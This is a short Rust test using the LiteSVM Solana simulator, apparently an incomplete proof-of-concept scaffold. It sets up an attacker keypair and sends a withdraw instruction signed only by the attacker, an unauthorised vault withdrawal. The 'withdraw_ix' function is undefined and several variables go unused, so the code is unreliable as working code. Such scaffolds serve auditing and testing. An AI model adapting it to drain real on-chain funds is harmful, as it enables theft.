use litesvm::LiteSVM;
use solana_sdk::account::Account;
use solana_sdk::instruction::Instruction;
use solana_sdk::pubkey::Pubkey;
use solana_sdk::signature::{Keypair, Signer};
use solana_sdk::transaction::Transaction;

fn send(svm: &mut LiteSVM, ix: Instruction, signers: &[&Keypair]) {
    let payer = signers[0].pubkey();
    let tx = Transaction::new_signed_with_payer(&[ix], Some(&payer), signers, svm.latest_blockhash());
    svm.send_transaction(tx).unwrap();
}
fn report(svm: &LiteSVM, who: &Keypair) { println!("{}", svm.get_balance(&who.pubkey()).unwrap()); }

#[test]
fn exploit() {
    let mut svm = LiteSVM::new();
    let admin = Keypair::new();
    let attacker = Keypair::new();
    let vault = Pubkey::new_unique();
    let pool_pda = Pubkey::new_unique();
    send(&mut svm, withdraw_ix(&attacker.pubkey()), &[&attacker]);
    report(&svm, &attacker);
}
